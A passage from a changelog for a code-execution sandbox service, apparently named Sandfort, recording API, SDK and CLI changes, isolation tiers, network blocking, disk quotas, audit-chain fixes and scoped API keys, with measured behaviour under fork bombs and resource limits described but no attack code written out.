  died or closed the connection in the middle of a run, or the context was deleted in the middle of a run) (5a5d364,
  `src/sandfort/toolbox/code_contexts.py`, `src/sandfort/api/schemas/toolbox_process.py`).
  (2026-11-06).
- **SDK: `RATE_LIMITED` is retried for all methods, typed exceptions, bounded blocking
  create, `with` on handles**: a 429 with the code `RATE_LIMITED` is retried for every method (also
  for `POST` without a key, `PUT`, and `PATCH`), because the server did not process the request; `QUOTA_EXCEEDED` is still
  never retried. New exceptions `IdempotencyMismatch` (422) and `ServiceUnavailable` (every
  503; `CapacityExceeded` is a subclass for `CAPACITY`; both have `retry_after_s`); all derived from
  `SandfortSDKError`. `create_sandbox(wait=True)` honors `wait_timeout_s` even when the server holds create
  open until start: the read timeout is `wait_timeout_s` plus 5 s, and expiry raises `SandboxTimeoutError`
  (create may still finish on the server; with `idempotency_key` the same call returns the sandbox, and with
  `delete_on_failure` and `name` the client tries once to delete the sandbox by name). Replaced in
  0b1fd99: a single deadline for the whole create, and deletion by name only for a sandbox that this call created
  (see "Round 30"). `Sandbox` and
  `AsyncSandbox` are context managers that delete the sandbox on exit (a sandbox that has already gone away
  is ignored) (73f6fcc, `sdk/python/src/sandfort_sdk/handles.py`, `_requests.py`, `exceptions.py`).
  (2026-11-06)
- **SDK: context interrupt, `CellResult`, `StopReason`**: `ctx.interrupt()` (sync and async) returns
  `True` when an interrupt was sent to the kernel, `False` when there is no live kernel. `ctx.run(...)` returns `CellResult`:
  all `ExecResult` fields plus `result` and `error` (`CellError` with `type` and `message`). The module
  `sandfort_sdk.stop_reasons` exposes a `StopReason` literal with all values, including
  `queue_timeout` and `context_lost`. `CodeContext` and `AsyncCodeContext` are context managers that
  delete the kernel on exit (a context that has already gone away is ignored) (f1c052e,
  `sdk/python/src/sandfort_sdk/code_contexts.py`, `stop_reasons.py`). (2026-11-06)
- **Rounds 21-26: `stop_reason`, sandbox reset, `code_run` in the working directory, default
  network block, OpenAPI, and operational documentation**: the result of `process/execute` and
  `process/code-run` has a `stop_reason` field (`timeout`, `output_limit`, `sandbox_stopped`,
  `killed`, or `null` on normal exit); it is derived only from result flags, never from the text
  of the output, and `killed` means SIGKILL (exit 137), including OOM kill. A command stopped at
  `timeout_s` now writes "the command was stopped after N s (timeout)" to stderr (exit 124), and the SDK
  sandbox handle exposes `auto_stop_minutes` and `auto_delete_minutes` (63b3d72). `POST
  /v1/sandboxes/{id}/reset` (SDK `sbx.reset()`, CLI `sandfort sandbox reset`) replaces the container
  of the sandbox with a new one from the same image and the same specification: id, name, labels, resources, env, network
  policy, isolation tier, mounted volumes, and auto timers remain, and everything written to the old
  container is lost. It is allowed from `started` and `stopped` (the state stays the same), and returns 409 in
  other states, while a snapshot is in progress, and when the lifecycle runs as jobs; audit records `sandbox.reset`
  and `sandbox.reset_failed` (975b76f). Reset resilience: a concurrent stop or reconcile does not leave
  an orphan container (409 with the new state), and a driver failure after the old container is removed
  moves the sandbox to `error` with a reason (6be6470); the reconciler skips drift repair only
  for a sandbox with a recent `sandbox.reset` audit event (db7bb93). `code_run` writes the script as
  `main.<extension>` into a private per-call directory under `/tmp`, which is deleted after the call
  (7202c31), and it runs in the sandbox's working directory, so relative paths see the user's
  files; the optional `cwd` field (SDK `sbx.process.code_run(..., cwd=...)`) changes it. The traceback therefore
  shows an absolute path whose file name is `main` plus the language suffix, and the directory changes
  (b58a0ff). `SANDFORT_DEFAULT_BLOCK_NETWORK` (default `false`): a create without a network
  policy gets `block_all`; an explicit `true` or `false` in the request wins, and an egress allowlist (even
  an empty one) keeps its own rules (a5b9390). CLI `sandbox create` accepts `--block-network` and
  `--no-block-network` (b58a0ff). The OpenAPI spec declares error responses (400, 401, 403, 404,
  409, 422, 429, 500), binary operations (upload, download), and SSE operations, has clean
  `operationId`s, and the live spec is equal to the exported one (a55b858); the committed spec was regenerated
  (a5708a2, 714452f) and now has 78 HTTP operations in 60 paths. Fixes: `uvicorn` is a core
  dependency, so a plain install can start the server (2dec3b7), and the audit append on Postgres takes
  `FOR NO KEY UPDATE` only on the org row, which removes a deadlock that under load
  gave 500 on exec (cb01b30, 15d451f). Deploy and operations: a Kubernetes kit for a single
  host-networked sandbox node with a prod configmap, seccomp, probes, NetworkPolicy,
  Ingress, and alerts (65a0310), `deploy/node-setup.sh` prepares Docker storage, gVisor, and
  optional Kata (53166aa), `docs/operations.md` gets topology, upgrade and rollback, backup
  of node data, monitoring, and sizing, and `SECURITY.md` is added to the repo root (4871ea2).
  Documentation: a new recipe `docs/recipes/run-code-button.md` for a "Run code" button for students,
  the beta connect guide gets a section "REST API", `stop_reason`, reset, and instructions for a grader/eval
  harness, and `docs/governance.md` clarifies the encryption of webhook secrets
  (`SANDFORT_WEBHOOK_SECRET_KEY`, required in `prod`) and records reset and
  `SANDFORT_DEFAULT_BLOCK_NETWORK`. Open: there is no published container image, and multi-node
  Kubernetes is not a supported topology by default (see `.context/known-issues.md`).
  (2026-11-05)
- **SDK: `sbx.process.start(command, ...)`**: starts a background command in one call (a new
  session, or an existing one via `session_id=`) and returns a handle with `info()`, `logs()`, `follow()`,
  `kill()`, and `wait()`; leaving `with` / `async with` kills the command if it is still running (e8bab35,
  `sdk/python/src/sandfort_sdk/background.py`). It replaces `create_session` +
  `execute_session_command(run_async=True)` + `kill_command`; without `timeout_s` the default
  budget of 60 s applies. Documented for `AsyncClient`: cleanup after cancellation is guaranteed only
  when the client is closed (`async with AsyncClient(...)` or `await client.aclose()`); a bare
  `asyncio.run` that never closes the client can still leave a cancelled create behind. On the hosted
  beta the create request itself returns only when the sandbox is started, so `wait_timeout_s` does not limit
  create; `asyncio.wait_for(...)` is for that, and cleanup works with it (since 73f6fcc and 0b1fd99
  `create_sandbox(wait=True)` has a single deadline `wait_timeout_s` for the whole blocking create, see
  "Round 30"; `asyncio.wait_for(...)` remains for your own deadline). (2026-11-04)
- **API keys bound to labels, a cancellation-safe SDK, and exec interruption when the
  client disappears**: `POST /v1/api-keys` accepts an optional `sandbox_labels` (`{key: value}`, at most 8
  pairs; names with the prefix `sandfort.` are reserved) (1a5f1d0, 3ecdda8). A key with that scope
  sees and modifies only sandboxes whose labels contain all those pairs: the others respond 404 (existence
  is not revealed), the list is filtered, a create through the key adds the pairs to the labels (a label that
  contradicts the scope is 403 "this API key is limited to sandboxes labelled k=v"), and a label change
  that takes the sandbox out of scope is 403. A key with a scope can create only keys whose scope
  contains all of its pairs (403 with `excess_labels`). Snapshots, volumes, keys, usage, and
  audit remain at the org level, workers are not bound by the scope, and forwarded (multi-node)
  requests carry the caller's credential and are checked on the target node. The SDK and CLI do not manage
  API keys: a key with a scope is created through the REST API. The earlier limitation "scopes apply
  per action, not per sandbox" in `docs/governance.md` has been replaced by this description.
  `AsyncClient.create_sandbox(..., delete_on_cancel=True)` (default): when a task that is waiting
  is cancelled during the create request or while waiting for `started`, the sandbox is deleted in the background (5ab9bca);
  `aclose()` and leaving `async with` wait at most 10 s for those deletions (a5dcef0).
  `delete_on_cancel=False` leaves the sandbox, but a create cancelled mid-request then cannot
  report its id. `SandboxTimeoutError` now carries `sandbox_id` and `state`; `SandboxFailedError`
  carries `sandbox_id`, `state`, and `error_reason`, and the sandbox stays in the `error` state until it is deleted.
  A synchronous exec (`process/execute` and `process/code-run`) is cancelled, and its process tree
  killed, when the client disconnects (the server checks every 0,5 s) (a2384a9). Asynchronous commands in
  a session keep running when the log follower is interrupted; they are stopped with `kill_command`.
  Documentation (`docs/governance.md`, `marketing/pilot/beta-connect-guide.md`) updated:
  the exact canonical form of an audit row with a reference verifier (API key and quota events
  currently do not record IP, user agent, or request id), `link_broken` findings affect only 3 of 5
  evaluation orgs of the beta, 409 `CONFLICT` messages differ only by message, `exec -i`
  accepts only UTF-8 text, `cp` reports archive bytes, and a closed PTY can remain in the list
  while the limit of 8 counts live terminals. (2026-11-04)
- **Governance reference (`docs/governance.md`)**: new documentation for platform and compliance
  reviewers, verified against the code. It covers 12 API key scopes with endpoints per scope (and
  routes without a scope: `/healthz`, `/readyz`, `/metrics`, `/console`, SSO exchange, and the PTY websocket
  is authenticated with a one-time token), rate limit (`SANDFORT_RATE_LIMIT_ENABLED`,
  `SANDFORT_RATE_LIMIT_REFILL_PER_S`, `SANDFORT_RATE_LIMIT_BURST`, 429 `RATE_LIMITED` with
  `Retry-After`), audit (what is recorded and redacted, `request.denied`, hash chain, `audit-verify`,
  `audit-export`, `GET /v1/audit-events/verify` and `/export`, `SANDFORT_AUDIT_RETENTION_DAYS`),
  metering (disk is sampled, not allocated), webhooks (13 event types, Standard Webhooks signature,
  6 attempts, SSRF rules), data retention and deletion, telemetry, and isolation tiers.
  The limitations are stated in the same text: scopes apply per action, not per sandbox or label (for
  binding per sandbox a gateway in front of the API is needed), audit digests for `args` and `stdin` have no salt,
  `/metrics` has no authentication, and the web terminal loads xterm from a public CDN. The connect guide for
  the beta links to that reference, gives a list of scopes instead of advice about a "narrower key", and records the findings
  of round 12 (`/.sandfort-reserve` is not touched, upload over an existing file on `microvm`,
  times for malicious submissions, classification order). (2026-11-04)
- **Per-sandbox disk size outside the `prod` environment and gVisor `/tmp` in the root file system**:
  `SANDFORT_ENFORCE_DISK_QUOTA=true` turns on enforcement of `disk_gib` outside the `prod` environment as well
  (ee34447). If enforcement is requested and the host does not support it (no XFS project quota), the server
  refuses to start instead of silently continuing without a limit (6620ebb). The hosted beta now runs
  on overlay2 over XFS with project quota and has `SANDFORT_ENFORCE_DISK_QUOTA=true`, so
  `disk_gib` is enforced on all three tiers: with `disk_gib=1` a write of 1,5 GiB stops at 1 GiB (1073676288
  bytes; `dd` exits with 1, "no space left"), both in `/tmp` and in `/root`, on `container`, `gvisor`, and
  `microvm`, and the sandbox keeps running (verified on the beta, 2026-11-04). gVisor sandboxes no longer
  have a separate volume on `/tmp`: before every gVisor start Sandfort places an empty marker
  `/tmp/.sandfort-keep`, so gVisor keeps `/tmp` in the root file system. Therefore `/tmp` is covered by
  the disk quota and is included in snapshots on all tiers, and file upload and download under `/tmp` work.
  The marker is not deleted: if `/tmp` is empty at start, gVisor mounts a private in-memory `/tmp`
  that file transfer does not see. gVisor sandboxes created before 2026-11-04 keep the old `/tmp`
  volume until deletion. Self-hosted installations without XFS project quota remain unchanged.
  (ee34447, 6620ebb, e0501cb, 2026-11-04)
- **Dead `microvm`, network without DNS, and isolation tier on the snapshot**: a sandbox on the `microvm` tier
  that dies reports a clean stop message and `sandbox_stopped` instead of a Rust backtrace, even when
  Docker only shows that the container stopped (detection goes by Docker's state, not by the text
  of the error; this also applies to `gvisor`). Sandboxes with `block_network=True` no longer expose the DNS configuration
  of the host: name lookups fail immediately on every tier. A snapshot now records the isolation tier of the sandbox
  it was created from (new `isolation` field on the snapshot, migration 0014), and a sandbox created from
  it without an explicit `isolation` gets the same tier; an explicit `isolation` takes precedence.
  If the recorded tier is not available, creation is rejected with 422 that lists the available tiers.
  Snapshots from a public image or an image spec have no recorded tier. The documentation of the `microvm` tier
  was corrected after a second evaluation on the beta: creation to started takes about 4 s (six measurements
  3,70-3,96 s, median 3,84 s), and about 8-9 s with `block_network=True`; exceeding memory kills
  the program (OOM, exit 137), and the sandbox keeps running; a fork bomb can stop the whole `microvm`.
  (bda761c, 816517d, a916880, 2026-11-04)
- **`microvm` tier enabled on the hosted beta**: `GET /v1/isolation` returns the available tiers
  `container`, `gvisor`, and `microvm`, and the default remains `gvisor`. `microvm` uses Kata
  Containers 4.3.1 (Rust runtime, QEMU) on the KVM of the beta VM (nested virtualization); each
  sandbox has its own guest kernel (it reported 6.18.56, not the host's 6.8). Measured once on the beta:
  creation to started about 4 s (six measurements 3,70-3,96 s, median 3,84 s; start 3,7 s), and about
  8-9 s with `block_network=True` (the other tiers are well under a second). DNS for `microvm`
  goes through the same public resolvers as `gvisor`. On a network with an allowlist a DNS lookup now immediately
  fails on `gvisor` and `microvm` (fail-fast); on the `container` tier names are still resolved through
  the Docker resolver, which is a DNS side channel and is stated in `docs/isolation-tiers.md`. The result
  of exec now carries `sandbox_stopped` (REST field, SDK `ExecResult.sandbox_stopped`; the CLI prints
  a hint to start the sandbox again): true when the sandbox of the command stopped (exceeding a limit
  on `gvisor`). When the command output reaches the limit of 1 MiB, the command is stopped, the result
  has `truncated=true`, and stderr says "the command was stopped because its output exceeded the
  limit of 1048576 bytes". `no_proxy` keys are hidden from the sandbox response. Limitations:
  the per-sandbox disk size is not enforced on the beta (storage has no project quota); the `container` tier
  shares the host kernel; gVisor is a user-space kernel, not a hardware boundary; the Firecracker
  driver is still a skeleton and is not offered. (870a42f, 213dd6d, 2026-11-04)
- **Isolation tiers per sandbox**: isolation is chosen at creation from three tiers, `container`,
  `gvisor`, and `microvm`. Create accepts an optional `isolation` field (omitted means the default
  tier of the deployment), every sandbox response carries `isolation`, and `GET /v1/isolation` returns
  `{"default": ..., "available": [...]}`; a tier that is not available gives 422 with a list of the available ones.
  The deployment maps tiers to Docker runtimes through `SANDFORT_ISOLATION_RUNTIMES` (e.g.
  `container=,gvisor=runsc,microvm=kata`) and selects the default through `SANDFORT_DEFAULT_ISOLATION`.
  SDK and CLI: `isolation=` in `create_sandbox`, `client.isolation()`, `sandfort sandbox create
  --isolation` and `sandfort sandbox isolation`. gVisor fixes: a host-backed volume on `/tmp`
  (file upload and download and `code_run` work under `runsc`), DNS works through `SANDFORT_GVISOR_DNS`
  (ab5db24), and a sandbox that exceeds its limits reports a clean message with exit code 137. A sandbox
  whose container exits on its own now becomes `stopped` and can be started, instead of `error` (4a2866c);
  it is detected within a few seconds through docker exit events (a31a0f3) and through exec.
  The measured overhead of gVisor and the behavior under limits are documented in `docs/isolation-tiers.md`
  (4854d5a): create, exec, CPU-bound work, and file transfer are approximately the same as on `container`, and
  spawn- and small-file-heavy operations are, in our measurements, about 3x to about 9x slower (more for
  fork-heavy shell loops). Limitations: `microvm` (Kata Containers) has meanwhile been enabled on
  the beta (see the item above); gVisor is a user-space kernel, not a hardware boundary; the `container` tier shares the kernel
  of the host. (2026-11-04)
- **Connect guide v6**: aligned with the shipped CLI and with beta facts that the persona
  evaluators found missing — Python 3.12+ as an explicit prerequisite; all new CLI flags
  (`--auto-stop`/`--auto-delete`/`--env`/`--label`/sizing/`--egress`/`--mount`/`--block-network`,
  `snapshot create --wait`, `sandbox list --state/--label`); env variables for agents/CI; `error`
  state and "no such image or snapshot" for a bad reference; a note that the beta runs `runc` (without gVisor);
  that `audit-verify`/`audit-export` are an admin CLI and not an API; that SSO/SCIM are not enabled on the beta; and
  the removal of a dead link to the "security page". (2026-11-03)
- **CLI `sandbox list` filters and `--block-network`**: `sandfort sandbox list` now accepts `--state`
  and `--label KEY=VALUE` (repeatable), so the list does not have to show all `destroyed` tombstone rows;
  `sandfort sandbox create` gets `--block-network` (blocks all outbound traffic). CLI messages about
  errors now also show structured `details` (e.g. the per-sandbox maximum from 422, or the field that
  failed validation), which were previously available only through raw REST. A finding from the persona verification
  round (4 of 5). (2026-11-03)
- **Create-time knobs in the CLI**: `sandfort sandbox create` now exposes `--auto-stop`,
  `--auto-delete` (minutes; negative = never, zero = delete immediately after stop),
  `--env`/`-e` and `--label`/`-l` (both `KEY=VALUE`, repeatable) and `--cpu-millicores`/`--memory-mib`/
  `--disk-gib` (resources; ones not given fall back to SDK defaults). `sandfort snapshot create`
  gets `--wait`, which blocks until the snapshot is ready. Previously these parameters existed
  only in the Python SDK, so a CI user could not set an auto-delete backstop from the command
  line. A finding of the CI/CD evaluation. (2026-11-03)
- **Egress allowlist in the CLI and TypeScript SDK**: `sandfort sandbox create --egress <host>`
  (repeatable) and `egressAllowlist` in TS `createSandbox`. Previously this main network
  restriction was available only through REST and the Python SDK. A finding of an external Node evaluation.
  (2026-11-03)

#### Fixed
- **Sandbox reset no longer ends in `error`**: the reset saves the reference of the new container on the row
  before it starts it, so in that window the row pointed to a container in the `created` state that
  the reconciler reads as "created, never started" and moves the sandbox to `error`. The reconciler now
  skips such a row while any `sandbox.reset` event exists for it within the last
  `RESET_SETTLE_S` (60 s), regardless of `driver_ref`; a crash between the saved reference and the start
  is resolved by the first pass after that window (72be987, `src/sandfort/workers/reconciler.py`).
  (2026-11-06)
- **Clearer messages**: the message for a stopped sandbox reads "the sandbox stopped while running
  this command (a resource limit was hit or its main process ended); start it again" and no longer
  attributes the death only to memory (`SANDBOX_DIED_MESSAGE`, `src/sandfort/drivers/docker/exec.py`).
  409 `no_container` carries `details.state` and a message per state: for `stopped` "sandbox has no container
  instance; start it first", for `destroying` and `destroyed` "the sandbox was deleted; create a new
  one" (`no_container_message`, `src/sandfort/errors.py`); the toolbox guard for a sandbox that is not
  started still writes "sandbox is <state>; toolbox calls require a started sandbox", so the client
  branches on `details.state`, not on the message. An image pull failure names both causes: "could not
  pull <ref>: the registry did not answer (a transient network problem, or a registry host that
  does not exist); check the name, then try again", without the resolver address. The traceback of a cell
  of a persistent context now also shows the source code line (`linecache` entry of the kernel). The description
  of the export route says that the tar does not carry the repository and that `docker load` prints the image id, so it has to be
  tagged manually (c374dc6, `tests/test_r30e_messages.py`). (2026-11-06)
- **Snapshot export does not carry the platform reserve file**: the tar returned by `GET
  /v1/snapshots/{id}/export` is filtered member by member (without buffering the whole tar) and omits
  `/.sandfort-reserve`, a file that means nothing outside Sandfort; other members keep their name, mode,
  owner and time (f7378e6, `src/sandfort/drivers/docker/tar_filter.py`,
  `image_export.py`). (2026-11-06)
- **Round 29: per-key sandbox limit, snapshot export, persistent Python context, endpoint
  status, SDK additions**: (1) `POST /v1/api-keys` accepts `max_sandboxes` (1 to 1000, requires a non-empty
  `sandbox_labels`); a sandbox create with a key that already holds that many live sandboxes in its scope
  answers 429 `QUOTA_EXCEEDED` with `details.limit` `key_max_sandboxes` (`details.max`,
  `details.current`). Counting happens in the transaction that writes the row, under the quota lock. A key with
  a limit can create only keys with a limit that is not larger than its own (403). It does not
  replace the org quota (d98cfa5, `src/sandfort/services/sandboxes.py`,
  `src/sandfort/services/api_key_admin.py`, migration `r0016_api_key_max_sandboxes.py`).
  (2) `GET /v1/snapshots/{id}/export` sends a `ready` snapshot as a tar (`docker save`, scope
  `snapshots:read`); other states answer 409 `INVALID_STATE`, and a driver without export 409
  `CONFLICT` with the reason `unsupported_mode`. The export is recorded in the audit as `snapshot.exported` before
  the transfer starts. The tar carries only the file system and the safe image configuration, without a repository and tag, so
  `docker load` prints the image id; registering a snapshot
  on another server always pulls from the registry and rejects the reserved repository, so the image has to be
  renamed and pushed to a registry the target server can pull from (c4747ec,
  `src/sandfort/api/routes/snapshots.py`). (3) `start()` starts a sandbox whose container died while the
  row still said `started` (43dbc61). (4) Public `GET /v1/status` (no key): `status` (`ok` or
  `degraded`), `version`, `build_sha` (`SANDFORT_BUILD_SHA`), `started_at` and `notice` from the file
  `SANDFORT_STATUS_NOTICE_FILE`, which is read on every request (at most 2 KiB; the prefix `degraded:`
  sets the status); 503 is documented in the spec (c05a30d, `src/sandfort/api/routes/health.py`).
  (5) Persistent Python code contexts: `.../toolbox/code-contexts` (create, list, delete, `run`).
  Variables, imports and loaded data survive between runs; the value of the final expression is
  printed; a cell exceeding `timeout_s` reports `timed_out` (124), and the state remains. The state is lost on
  stop, reset and delete of the sandbox and when a cell kills the kernel; Python only, the image requires `python3`.
  `code_run` is still a new process (5aa1a8c, `src/sandfort/toolbox/code_contexts.py`). (6)
  The Python traceback from `code_run` names `main.py` instead of the private run directory; other
  languages still show the directory (e61bc9c, `src/sandfort/toolbox/code_run.py`). (7)
  `sandbox_deleted` and `sandbox_reset` are also named when the exec ends with a bare SIGKILL exit (5214b20), and
  the deferral after a reset applies to every recent container reset of the row, with `sandbox_reset` reported
  before the row moves (118b170). (8) The exported `openapi/sandfort.v1.json` is regenerated
  (list `include_destroyed`, stop reasons, error glossary) (0b09531). (9) Python SDK and CLI:
  retries with jitter (a random pause between half and the whole of the backoff time, at most 8 s),
  `Retry-After` as seconds or an HTTP date, 429 `QUOTA_EXCEEDED` is not retried, 409 `in_progress`
  is retried for POST with `Idempotency-Key`; `include_destroyed` on `list_sandboxes` and
  `iter_sandboxes` (CLI `sandbox list --all` again shows destroyed sandboxes); `client.get(ime)`
  with `AmbiguousSandboxName`; `create_sandbox(delete_on_failure=True)` deletes a sandbox in the `error` state
  before it raises `SandboxFailedError`; `client.export_snapshot` and `sandfort snapshot export`;
  `client.status()`; `create_api_key`, `list_api_keys`, `revoke_api_key`; `sbx.code_contexts`
  (c989b1b, `sdk/python/src/sandfort_sdk/`, `cli/src/sandfort_cli/snapshot.py`). Documentation:
  the beta guide is self-contained (the scope table and the rule descriptions that previously pointed to
  the governance reference, a recipe for the "Run code" button inside the guide, a hardening recipe for a grader with
  `setpriv`, snapshot export, code contexts, status and problem reporting), `docs/operations.md`
  (request id format, "Status notice", "Snapshot export"), `docs/recipes/run-code-button.md`,
  `.context/known-issues.md` (closed items: per-key limit, snapshot export, interpreter
  state, status endpoint).
- **Round 28: deferral after reset by `previous_driver_ref`, accurate exec stop reasons,
  list without destroyed sandboxes, 422 for unknown fields, SDK retries and idempotent create,
  error glossary**: (1) The audit record `sandbox.reset` carries `previous_driver_ref` (the container that
  the reset removes), and the reconciler and the exec death path defer the sandbox only while the row still points to
  that container (or `driver_ref` is empty, or the record predates the key). A sandbox that dies right
  after a reset (a fork bomb in the fresh container) is now moved to `stopped` immediately, instead of the sandbox remaining about
  a minute (the `RESET_SETTLE_S` window of 60 s) in `started` (df4b1f2,
  `src/sandfort/workers/reconciler.py`, `src/sandfort/services/sandbox_reset.py`). (2) New
  `stop_reason` values `sandbox_deleted` and `sandbox_reset`: when exec returns `sandbox_stopped`, the route again
  reads the row, so a sandbox that another caller deleted or reset gets its own reason and
  stderr line ("the sandbox was deleted/reset while running this command"), and the row is not treated
  as an unexpected death; `exit_code` stays 137 and `sandbox_stopped` stays true. The timeout line
  now reads "the command was stopped after N s (timeout); pass a larger timeout_s (up to 3600) to
  allow more time" (the sentence at the time; it was changed in round 36, see Round 36) (f871381, `src/sandfort/api/routes/toolbox/process.py`,
  `src/sandfort/api/schemas/toolbox_process.py`). (3) `GET /v1/sandboxes` without a `state` filter
  hides `destroyed` sandboxes; `include_destroyed=true` or `state=destroyed` shows them.
  `CreateSandboxRequest` and `CreateApiKeyRequest` reject unknown fields with 422 (for example
  `max_sandboxes` on a key is no longer silently ignored) (ff4f8f0). (4) Python SDK: `Client` and
  `AsyncClient` accept `max_retries` (default 2, `0` disables); GET, HEAD, DELETE and POST with
  `Idempotency-Key` are retried on 429 (after `Retry-After`, at most 30 s), 503 and a transport
  error (0,5 s, 1 s, 2 s ..., at most 8 s); other requests and streams are not retried.
  `create_sandbox(idempotency_key=...)` sends `Idempotency-Key` (a7ce00b,
  `sdk/python/src/sandfort_sdk/client.py`, `_requests.py`). (5) The glossary of errors, reasons for 409 and
  `stop_reason` values is in the `info.description` of the OpenAPI document and in `docs/operations.md`
  ("Client-facing errors") (54b82cf). Documentation: the beta guide (reset as recovery for the grader,
  hidden tests in a separate sandbox, the data analysis path, list, retries, the new
  `stop_reason`, API key management, data egress without snapshot export, links to the
  governance reference replaced), the pilot pitch (isolation tiers on the beta, numbers from
  `context/metrics-snapshot.md`), README and `context/positioning.md` (number of tests and operations),
  `.context/known-issues.md`. Open: there is no limit on the number of sandboxes per key or per label,
  a snapshot cannot be exported, there is no interpreter state between `code_run` calls, the beta has no
  status page or version endpoint; SDK `list_sandboxes` has no `include_destroyed`, so CLI
  `sandbox list --all` no longer shows destroyed sandboxes.
- **Round 27: reasons for 409 CONFLICT, a separate 422 for untagged images, snapshot of a sandbox in the
  `error` state, known limitations**: (1) Every response with the code `CONFLICT` carries `error.details.reason`,
  a stable string, so the client does not have to parse the message text (4ac4558, `src/sandfort/errors.py`).
  Values: `name_taken`, `already_exists`, `concurrent_update`, `no_container`, `in_progress`,
  `in_use`, `closed`, `operation_failed`, `changed_during_reset`, `unsupported_mode`, `disk_full`,
  `runtime_conflict` and the fallback `conflict`. A driver conflict becomes `disk_full` or
  `runtime_conflict`. `INVALID_STATE` (also status 409) is a separate code and has no `reason`. (2) A reference
  to an untagged image (`moby-dangling`) gets its own 422 message ("untagged images (moby-dangling)
  are not accepted; pass an image name such as python:3.12-slim"); previously it got the message about
  the reserved repository `sandfort-snapshot`, which was misleading (272f9f2). (3) A sandbox in the
  `error` state whose container still exists can be saved into a snapshot (272f9f2,
  `src/sandfort/services/snapshots.py`): the commit works on a container that is not running, so the data
  of a sandbox with a full disk is recovered by creating a new sandbox from the snapshot with a larger
  `disk_gib`. The cause does not change: start needs free blocks in the layer with the quota, and the reserve
  `/.sandfort-reserve` is in the file system of the sandbox itself; a sandbox in `error` still cannot be
  started. If the container is already gone, the snapshot fails. (4) Documented open limitations
  (no code change): microvm create with `block_network=True` takes about 5 s longer (on the hosted
  beta 2026-11-05: about 3,9 s with network, 8,6 to 9,0 s with `block_network`; gvisor about 0,35 to 0,47 s in
  both cases), because the Kata runtime-rs shim in Docker network mode `none` does not find an interface and waits for its own
  rescan timeout of about 5 s; the workaround was not applied, because an internal bridge network would give the sandbox
  an interface and weaken the guarantee that there is no network. Sandbox names are unique per org and across
  the boundaries of keys with labels, so a key with labels learns that a name exists outside its scope (without an id
  and data); the recommendation is to not set a name or to prefix it by scope. Updated are
  `.context/known-issues.md`, `docs/isolation-tiers.md` and the beta guide.
- **Rounds 12 and 13: audit chain fork on Postgres, disk measurement, upload, CLI and PTY exit code**:
  (1) Under parallel load on Postgres, concurrent writes of audit events for the same org
  read the same chain head and both linked to it, so the chain forked. `GET
  /v1/audit-events/verify` on the evaluation orgs of the hosted beta reported 93 findings
  `link_broken` (27, 51 and 15 in 3 of 5 orgs) and no `hash_mismatch`: no event was
  modified. Writes are now serialized per org with a Postgres advisory transaction lock; after
  the fix, 40 parallel audited requests added 40 events with no new findings (6fe71aa). SQLite
  installations were not affected. Existing breaks remain in the chain (the audit trail is not rewritten) and
  verify still reports them; all of them predate the fix. (2) `GET /v1/audit-events/export` (NDJSON
  with `prev_hash` and `hash`) and `GET /v1/audit-events/verify` are in the OpenAPI spec (fc4077e, 85ade9b,
  97052f7). (3) Disk is measured: the Docker driver reports the size of the writable layer, so `disk_gib_seconds`
  is no longer always 0 (92ce691). `GET /v1/org/usage?group_by=sandbox|label:<key>` groups consumption by
  sandbox or by label (afca6c3). (4) A failed upload to a full disk deletes its partial file, an upload
  above the limit is rejected based on `Content-Length` before the body is sent, and exec no longer leaves pid
  files in `/tmp` (5be56d1). (5) CLI: `cp -r` on download unpacks the contents of a directory and
  accepts a trailing slash on the path; all commands on a sandbox give a start hint and exit 125;
  `cmd logs --follow` exits with 137 or 124 respectively, with a message for killed and timed-out commands; `preview`
  warns about a stopped sandbox (be74622). (6) `sandfort shell` and the PTY session in the SDK report
  the exit code of the remote shell (websocket close code 4000 + n; SDK `PtySession.exit_code`) (94019b2).
  (7) `SANDFORT_WEBHOOK_REQUIRE_HTTPS` rejects `http` URLs (it is enabled in `prod`), and `prod` refuses
  to start without `SANDFORT_WEBHOOK_SECRET_KEY`; the beta now sets both, so webhook URLs on the beta
  must use https (3ba0fc0). (8) A plain timeout no longer exceeds `timeout_s` by about 3 s on
  `gvisor` and `microvm`: `timeout_s=3` returned a response after 3,2 s (d46e442). (2026-11-04)
- **Round 11: interactive shell behind TLS, CLI additions, restart of a full disk, death instead of timeout**:
  (1) PTY behind a proxy that terminates TLS: the new setting `SANDFORT_FORWARDED_ALLOW_IPS` (default
  `127.0.0.1`; proxy addresses separated by commas, or `*`) tells uvicorn the addresses it may trust
  for the `X-Forwarded-Proto` and `X-Forwarded-For` headers, so websocket URLs get `wss` instead of
  `ws`; the SDK additionally changes a plain ws URL to wss when the base URL is https on the same host. On the hosted
  beta, `sandfort shell <sandbox>` and `sbx.pty.create()` work (PTY over https ran `echo` and
  returned the output) (272d151). (2) `sandfort exec -i` forwards the CLI stdin to the command; without `-i` stdin from
  a pipe is not sent and the CLI prints "sandfort: stdin is not forwarded to the command; pass -i to send
  it". A leading `--` before the command is accepted, and exec on a stopped sandbox ends with the hint "start
  it with: sandfort sandbox start <sandbox>". `sandfort sandbox list` hides `destroyed` sandboxes,
  `--all` shows them (b6af272). (3) `sandfort cp -r` copies directories in both directions; the contents
  of the directory are unpacked into the target path (created if it does not exist), the sandbox needs to have `tar`,
  and the archive is subject to the upload limit of 256 MiB (9f07a47). (4) `sandfort cmd start`, `cmd logs
  [--follow]` and `cmd kill` start, follow and stop background commands (with `--follow` the CLI exits
  with the exit code of the command); `sandfort preview <sandbox> <port>` prints the preview URL, and the SDK gets
  `sbx.preview(port)` which returns `PreviewInfo` (url, token, expiry) (8f38a00). (5) A sandbox
  written to until ENOSPC with 0 free bytes now restarts with its data on all three tiers
  (verified on `gvisor`, `microvm` and `container`); the reserve `/.sandfort-reserve` is emptied in place
  (truncate), so stop, start and snapshot of a full sandbox work. The file still must not be deleted: whoever
  deletes or truncates it loses protection until the next start, which recreates it (203370a). (6) Upload to
  a path that is already a directory answers with 409 Conflict "is a directory: <path>; upload to a file
  path inside it" (previously `gvisor` replaced the directory with a file). When a sandbox dies before or at
  the deadline, the result is exit 137 with `sandbox_stopped` true, not a timeout (124); in the evaluation 26
  of 29 `microvm` python fork bombs returned exit 137 within 6,1-12,7 s, and 3 returned 124 with an already
  dead sandbox. `timeout_s` is a budget, not an exact cutoff (a command with `timeout_s=10` returned after
  about 13 s). A classic bash fork bomb usually returns exit 0 in about 1 s on `gvisor` and `microvm`, and
  the NEXT exec reports `sandbox_stopped` (after up to about 5 s on `microvm`) (5243f36). The hosted beta was
  unavailable on 2026-11-04 from 15:08 to 15:46 (the host killed the QEMU of the VM for exceeding the limit
